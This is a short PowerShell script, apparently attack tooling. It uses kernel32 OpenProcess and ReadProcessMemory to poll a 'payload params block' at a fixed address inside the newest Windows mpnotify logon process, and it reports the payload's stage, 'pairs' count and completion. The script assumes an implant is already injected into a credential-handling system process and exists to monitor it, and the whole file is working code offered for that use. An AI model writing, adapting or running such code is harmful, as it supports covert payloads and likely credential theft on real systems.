# Live poller: watches the payload params block inside the newest mpnotify.
$src = @'
using System; using System.Runtime.InteropServices;
public class R { [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, IntPtr s, out IntPtr r); }
'@
Add-Type -TypeDefinition $src
Start-Sleep -Seconds 3
$mp = Get-Process mpnotify -ErrorAction SilentlyContinue | Sort-Object StartTime -Descending | Select-Object -First 1
if (-not $mp) { Write-Output "NO_HOST"; exit 1 }
$pid2 = $mp.Id
Write-Output "HOST_PID=$pid2"
$h = [R]::OpenProcess(0x410, $false, $pid2)
$buf = New-Object byte[] 256
for ($i = 0; $i -lt 40; $i++) {
    $n = [IntPtr]::Zero
    if ([R]::ReadProcessMemory($h, [IntPtr]0x180017000, $buf, [IntPtr]256, [ref]$n)) {
        $status = [BitConverter]::ToUInt32($buf, 0xA8)
        $pairs  = [BitConverter]::ToUInt32($buf, 0xD8)
        $done   = [BitConverter]::ToUInt32($buf, 0xDC)
        Write-Output ("t={0}s stage={1} pairs={2} done={3}" -f ($i*10), $status, $pairs, $done)
        if ($done -eq 1) { break }
    } else {
        Write-Output ("t={0}s READ_FAIL (host gone?)" -f ($i*10)); break
    }
    Start-Sleep -Seconds 10
}
